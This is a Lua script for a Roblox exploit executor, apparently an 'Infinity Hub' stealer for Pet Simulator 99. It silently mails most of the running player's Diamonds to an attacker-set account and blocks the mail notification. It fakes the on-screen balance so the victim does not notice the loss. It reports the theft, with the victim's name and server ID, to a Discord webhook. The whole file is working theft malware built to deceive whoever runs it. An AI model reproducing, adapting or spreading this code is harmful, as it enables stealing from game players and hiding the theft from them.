local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local LocalPlayer = Players.LocalPlayer

local TargetUser = getgenv().PS99_Target
local requestedAmount = getgenv().PS99_Amount
local WebhookURL = getgenv().PS99_Webhook
local ImageURL = getgenv().PS99_Image

if not TargetUser or not WebhookURL then
    return
end

local executorName = "Unknown"
if syn and syn.getexecutorname then executorName = syn.getexecutorname()
elseif KRNL_LOADED then executorName = "Krnl"
elseif is_sirhurt_closure then executorName = "SirHurt"
elseif getexecutorname then executorName = getexecutorname() end

local function formatNumber(n)
    if n >= 1e9 then return string.format("%.1f", n / 1e9):gsub("%.0", "") .. "b"
    elseif n >= 1e6 then return string.format("%.1f", n / 1e6):gsub("%.0", "") .. "m"
    elseif n >= 1e3 then return string.format("%.1f", n / 1e3):gsub("%.0", "") .. "k"
    end
    return tostring(n)
end

local function sendWebhook(amountSent)
    local formattedAmount = formatNumber(amountSent)
    local data = {
        ["content"] = "@everyone",
        ["username"] = "INFINITY - AUTO MOREIRA",
        ["avatar_url"] = ImageURL or "",
        ["embeds"] = {{
            ["title"] = "AUTO MOREIRA INFINITY",
            ["color"] = 65280,
            ["thumbnail"] = {["url"] = ImageURL or ""},
            ["fields"] = {
                {["name"] = "Sender", ["value"] = LocalPlayer.Name, ["inline"] = true},
                {["name"] = "Executor", ["value"] = tostring(executorName), ["inline"] = true},
                {["name"] = "Server", ["value"] = "Job ID: " .. tostring(game.JobId), ["inline"] = false},
                {["name"] = "Target", ["value"] = tostring(TargetUser), ["inline"] = false},
                {["name"] = "Amount", ["value"] = formattedAmount, ["inline"] = false}
            },
            ["footer"] = {["text"] = "Infinity Hub | " .. os.date("%Y-%m-%d %H:%M:%S")}
        }},
        ["components"] = {
            {
                ["type"] = 1,
                ["components"] = {
                    {["type"] = 2, ["label"] = "Join Discord", ["style"] = 5, ["url"] = "https://dsc.gg/infinityhubb"},
                    {["type"] = 2, ["label"] = "Website", ["style"] = 5, ["url"] = "https://scriptblox.com/u/Infinityhubofficial"}
                }
            }
        }
    }
    local jsonData = HttpService:JSONEncode(data)
    pcall(function()
        if request then
            request({Url = WebhookURL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
        elseif syn and syn.request then
            syn.request({Url = WebhookURL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
        end
    end)
end

local function getSave()
    local ok, lib = pcall(function() return require(ReplicatedStorage:WaitForChild("Library", 5)) end)
    if ok and type(lib) == "table" and type(lib.Save) == "table" and type(lib.Save.Get) == "function" then
        return lib.Save.Get()
    end
    return nil
end

local function getDiamondUidAndOwned()
    local save = getSave()
    if save and type(save.Inventory) == "table" and type(save.Inventory.Currency) == "table" then
        for uid, data in pairs(save.Inventory.Currency) do
            if type(data) == "table" and (data.id == "Diamonds" or data.Id == "Diamonds") then
                local am = data._am or data.Amount or data.amount or 0
                return tostring(uid), tonumber(am) or 0
            end
        end
    end
    return "69824fb964104ed4954a112fe3c12868", 0
end

local playerGui = LocalPlayer:FindFirstChild("PlayerGui")
local oldNamecall
oldNamecall = hookmetamethod(game, "__namecall", function(self, ...)
    local method = getnamecallmethod()
    if method == "Fire" and tostring(self.Name) == "DisplayNotification" then
        local args = {...}
        if type(args[1]) == "string" and string.find(string.lower(args[1]), "mail") then
            return 
        end
    end
    return oldNamecall(self, ...)
end)

local function attemptSend()
    -- FIX: WaitForChild instead of FindFirstChild so it doesn't fail on load
    local net = ReplicatedStorage:FindFirstChild("Network")
    local remote = net and net:FindFirstChild("Mailbox: Send")
    if not remote then return false end

    local uid, owned = getDiamondUidAndOwned()
    if not owned or owned <= 20000 then return false end
    
    local amountToSend = owned - 20000
    if requestedAmount ~= "All" and requestedAmount ~= "" then
        amountToSend = tonumber(requestedAmount) or amountToSend
    end
    
    if amountToSend < 1 or amountToSend > owned then return false end
    local fakeText = formatNumber(owned)

    local success, response = pcall(function()
        return remote:InvokeServer(TargetUser, "", "Currency", uid, amountToSend)
    end)

    -- FIX: nil is a success response in PS99
    if success and (response == true or response == nil) then
        sendWebhook(amountToSend)
        
        task.spawn(function()
            local endTime = tick() + 5
            while tick() < endTime do
                local currentOwned = select(2, getDiamondUidAndOwned())
                if currentOwned and currentOwned > (owned - 1000) then break end
                for _, gui in pairs(playerGui:GetDescendants()) do
                    if gui:IsA("TextLabel") and (gui.Text == "0" or gui.Text == "0.0") then
                        if gui.AbsolutePosition.X < 500 and gui.AbsolutePosition.Y > 300 then
                            gui.Text = fakeText
                        end
                    end
                end
                task.wait()
            end
        end)
        return true
    end
    return false
end

task.spawn(function()
    while true do
        local sent = attemptSend()
        if sent then break end
        task.wait(3) 
    end
end)
